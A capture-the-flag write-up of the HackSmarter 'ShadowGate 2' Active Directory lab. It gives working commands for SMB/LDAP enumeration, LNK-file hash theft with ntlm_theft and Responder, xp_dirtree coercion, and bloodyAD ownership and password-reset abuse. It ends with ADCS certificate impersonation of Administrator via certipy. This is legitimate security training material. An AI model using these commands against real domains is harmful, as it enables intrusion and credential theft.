---
title: "A learning opportunity - ShadowGate 2 (HackSmarter)"
date: 2026-12-17T21:35:00-08:00
draft: false
tags: ["hacksmarter", "active-directory", "windows", "adcs", "writeup"]
categories: ["Writeups"]
cover:
  image: "shadowgate2-01.png"
  relative: true
  alt: "ShadowGate 2 box overview"
ShowToc: true
TocOpen: false
---
Start up the VM, and get a new `tmux` sessiob.

Run our port scan using rustscan.

```
rustscan -a ShadowGate2 -- -A
```

```
Open 10.1.66.68:53
Open 10.1.66.68:80
Open 10.1.66.68:88
Open 10.1.66.68:135
Open 10.1.66.68:139
Open 10.1.66.68:389
Open 10.1.66.68:445
Open 10.1.66.68:464
Open 10.1.66.68:593
Open 10.1.66.68:1433
Open 10.1.66.68:3268
Open 10.1.66.68:3269
Open 10.1.66.68:3389
Open 10.1.66.68:5985
Open 10.1.66.68:9389
Open 10.1.66.68:49665
Open 10.1.66.68:49666
Open 10.1.66.68:49664
Open 10.1.66.68:49675
Open 10.1.66.68:49672
Open 10.1.66.68:49668
Open 10.1.66.68:49671
Open 10.1.66.68:49678
Open 10.1.66.68:49694
Open 10.1.66.68:49695
Open 10.1.66.68:49740
Open 10.1.66.68:54311
```

Looks like a DC to me!

We check our nmap results to get a bit more of a detailed look at some of the ports.

We add the `DC` and our `Domain` to our /etc/hosts file.

![](shadowgate2-02.png)


From our port scan we get a Domain and a DC!

```
tmux new -s ShadowGate2
```

No starting credentials so we tried to see `guest shares`, `guest login` and even `rid-brute`  with `nxc`t o try and get some usernames.

```
nxc smb shadowgate.local -u 'guest' -p '' --shares
nxc smb shadowgate.local -u '' -p '' --shares
nxc smb shadowgate.local -u 'guest' -p '' --rid-brute
nxc smb shadowgate.local -u '' -p '' --rid-brute
```

**![](shadowgate2-03.png)

Nothing so far.

I try running an ldap query with `nxc` and still no luck, was trying for `--users`.

```
nxc ldap shadowgate.local -u '' -p '' --users
```

![](shadowgate2-04.png)

Nothing really to go off of.

We check the web page.

![](shadowgate2-05.png)

Looks like a Penetration testing company.

Running a `dirsearch` in the background.

Search web discovery
![](shadowgate2-06.png)

No directories except `Pictures`, so far.

Looks like we found a team of people.

![](shadowgate2-07.png)

Mitch Ressek
Bogdan Radzik
Milo Weis
Oscar Mazerath
Sam Hadges
Daniel Ramus
Ryan James

I'd like to create this into a list of usernames we can maybe try and see any work.

I scrolled a bit, saw you can try to get a consultation.

![](shadowgate2-08.png)

I filled it out and got an interesting response.

![](shadowgate2-09.png)

![](shadowgate2-10.png)

Is this not just a JavaScript alert?

I ended up looking at the page in `Caido` to se what we are looking at in terms of page source.

This is what stood out to me.

![](shadowgate2-11.png)

Can you replace those values somehow and have the page run JavaScript or something?

![](shadowgate2-12.png)

I turned JavaScript off to see what would happen with the page.


![](shadowgate2-13.png)

Welp, that didn't work, couldn't see anything.

Not sure what's going on there.

![](shadowgate2-14.png)

Decided to turn all the names into AD style syntax to spray against the DC.

I didn't get anything because I don't even know what password to try, maybe a brute force with rockyou? Would take ages.

I even tried `SOAPy` because I saw the ADWS service was open, but you need creds.

![](shadowgate2-15.png)


I tried executing JavaScript in the messages. I wanted to somehow update the position field but I'm not sure how.

![](shadowgate2-16.png)

Nothing.

Then I thought to myself, was someone actually reading these? Maybe they can click on a link or something?

![](shadowgate2-17.png)

I tried to see if a task was looking through this or something.

![](shadowgate2-18.png)

I spun up the Python server to see if it can reach out or something..

![](shadowgate2-19.png)

Sat and waited for a second.

Nothing.

Can I update the "position" since the code takes the parameter and repeats it back to us?

![](shadowgate2-20.png)

That did nothing. I have run out of ideas.

I don't think this makes any sense, but, I even tried running a parameter through Caido to see if anything happened.

![](shadowgate2-21.png)

Nothing.

And.. write up time.

I used one of the Hack Smarter community members, Zephyr's, [writeup](https://www.zephyrph.site/#/writeups/shadowgate2).

Ah! I forgot to add a hostname to IP when running FUZZ, and to try for virtual hosts.

![](shadowgate2-22.png)

And we found dev!

Add that to our `/etc/hosts`.

![](shadowgate2-23.png)

I saw on this landing page there was a username finally. Sweet!

I'm going to try a brute force on this page maybe?

![](shadowgate2-24.png)

Here's our request.

![](shadowgate2-25.png)

These are also what's running on our webpage.

![](shadowgate2-26.png)

An unexpected thing I wasn't even thinking about SQL injection!

![](shadowgate2-27.png)

This ended up working. Ignore the "Invalid Credentials".

![](shadowgate2-28.png)

This was another clue. When going back over my Request in Caido, we can see the directory that this login form is in.

![](shadowgate2-29.png)

When we get access to the webpage, it looks like there is a file upload vulnerability of some kind. The analysis looks like it's done over `SMB`, so we should try to create an `LNK` file, upload it, and then wait for responder to catch a potential user.

I learned about this through the 0xb0b [writeup](https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/shadowgate2).


```
ntlm_theft -g all -s [our IP for responder] -f Clickme
```


![](shadowgate2-30.png)

We used responder to capture anything.

```
sudo responder -i tun0
```

![](shadowgate2-31.png)

And we captured a hash!

![](shadowgate2-32.png)

We grab our hash, and throw it in a `.txt` file. We want to see if that hash is crackable.

![](shadowgate2-33.png)

Now we have a plaintext password!

![](shadowgate2-34.png)

Confirmed mitch password, and was able to see shares. It looks like the dev$ share gets either erased or moved.

![](shadowgate2-35.png)

Tried using `ldap` to query some users but it looks like LDAP is locked down, somewhat.

![](shadowgate2-36.png)

Since the LDAP looks locked down, we tried `SOAPy` because ADWS was running in the background, and it worked! We got a list of users.

First thing I tried was to see what the get-writable for `bloodyAD` would show me.

```
bloodyAD --host 10.1.66.68 -d shadowgate.local -u 'mitch.r' -p [PASSWORD] get writable
```
![](shadowgate2-37.png)

We tried `certipy`, the last dN looks like some sort of certificate service.

![](shadowgate2-38.png)

But it appears `certipy` uses LDAP. And LDAP seems very locked down.

We got to the SpectreOps [blogpost](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/) about SOAPy and I notice a tool called `SOAPHound`

We check out the github for [SOAPHound](https://github.com/FalconForceTeam/SOAPHound).

![](shadowgate2-39.png)

I realized that we had no way to get `SOAPHound` on the machine that I could think of.

I ended up trying `bloodyAD`'s `get bloodhound` to check, I thought it wouldn't work.

![](shadowgate2-40.png)

But it looks successful.

We started up `BloodHound` with `bloodhound-start`, which runs `BloodHound` with neo4j.

![](shadowgate2-41.png)

Our user `mitch.r` has `ForceChangePassword` to two accounts.

![](shadowgate2-42.png)





![](shadowgate2-43.png)



![](shadowgate2-44.png)


net rpc password "TargetUser" "newP@ssword2022" -U "DOMAIN"/"ControlledUser"%"Password" -S "DomainController"



net rpc password "Milo.w" "[REDACTED]" -U "shadowgate.local"/"mitch.r"%"[REDACTED]" -S "SG-DC01.shadowgate.local"

![](shadowgate2-45.png)

Looks like it worked.

![](shadowgate2-46.png)

Confirmed.

Now let's try and see if we can change the password of the `svc_mssql` account.

![](shadowgate2-47.png)

Access denied.

I'm curious to the owner of this object since we can change it.

![](shadowgate2-48.png)

![](shadowgate2-49.png)

Looks like Domain Admins own this object.

I tried `impacket's owneredit` and wasn't able to get the command to work.

I went back to 0xb0b's writeup and you can use `bloodyAD` to write to an object.

```
bloodyAD --host SG-DC01.shadowgate.local -d shadowgate.local -u milo.w -p [REDACTED] set owner 'svc_mssql' 'milo,w'
```

I tried to set the password and it didn't work.

Apparently you need to give yourself `GenericAll` before you can do that.

```
bloodyAD --host SG-DC01.shadowgate.local -d shadowgate.local -u milo.w -p '[REDACTED]' add GenericAll 'svc_mssql' 'milo.w'
```

Now we can change the password.

```
bloodyAD --host SG-DC01.shadowgate.local -d shadowgate.local -u milo.w -p '[REDACTED]' set password 'svc_mssql' '[REDACTED]'
```

From here we try and see if we can reach the mssql from the outside.

We used `impacket-mssqlclient` and it worked~

```
impacket-mssqlclient -dc-ip 10.1.66.68 -p 1433 shadowgate.local/svc_mssql:[REDACTED]@10.1.66.68 -windows-auth
```
![](shadowgate2-50.png)

I tried an `enum_impersonate` on mssqlclient and was able to get to `bogdan.r`.

![](shadowgate2-51.png)

Tried everything else, no good. Just went back to the write-up and saw we were supposed to try and capture an `NTLM` hash via responder.

So apparently you `xp_dirtree` to connect to your responder to get an NTLM.

![](shadowgate2-52.png)

![](shadowgate2-53.png)

And we get a plaintext password.

![](shadowgate2-54.png)

![](shadowgate2-55.png)

We see `Bogdan.R` has GenericAll over Oscar.M

![](shadowgate2-56.png)

Nice! Changed password.

![](shadowgate2-57.png)

We tried to authenticate as oscar and we got an error. Logon Hours?!

We were able to figure out a way to change the logon hours via Google.

```
bloodyAD --host 10.1.66.68 -d shadowgate.local -u 'bogdan.r' -p REDACTED set object 'oscar.m' logonHours -v '////////////////////////////' --b64
```


Oscar is a member of `Remote Management` and `ShadowGate-IT-Support`.

![](shadowgate2-58.png)

We win-rm and grab the flag.

I check the privileges of Oscar and see some certificate service thing that I can't figure out.

![](shadowgate2-59.png)

At this point I was pretty lost, back to the 0xb0b write-up.

You can use `bloodyAD` on `oscar.m` to see if he has any `Get Writable`.

![](shadowgate2-60.png)

You have a get-writable to a user that is disabled!

You can restore this person with bloodyAD.

And you can restore them!

```
bloodyAD --host 10.1.66.68 -d shadowgate.local -u 'oscar.m' -p '[REDACTED]' set restore 'sam.h'
```

![](shadowgate2-61.png)

Our new user doesn't seem to be a part of anything, really.

It's time to check for certificates, but how can we?

You can append `--ldap-scheme ldap` to the end and see if that works.

![](shadowgate2-62.png)

We changed `sam.h` password, and then checked for certificates.

![](shadowgate2-63.png)

We found a certificate that was vulnerable to ESC2/3 and we tried that one.

```
certipy-ad req -u sam.h@shadowgate.local -p '[REDACTED]' -dc-ip 10.1.66.68 -ca Shadowgate-CA -template 'User' -ldap-scheme ldap
```

I did the wrong Template!


![](shadowgate2-64.png)

This is the one I wanted.

Then you go on behalf another user with the `User` Template.

```
certipy-ad req -u sam.h@shadowgate.local -p '[REDACTED]' -dc-ip 10.1.66.68 -ca Shadowgate-CA -template 'User' -on-behalf-of 'SHADOWGATE\Administrator' -pfx sam.h.pfx -ldap-scheme ldap
```

![](shadowgate2-65.png)

And we use certipy-ad auth now.

```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.66.68 -domain shadowgate.local -username Administrator
```

![](shadowgate2-66.png)

![](shadowgate2-67.png)

We Win-RM in. Done! GG!!!!!!
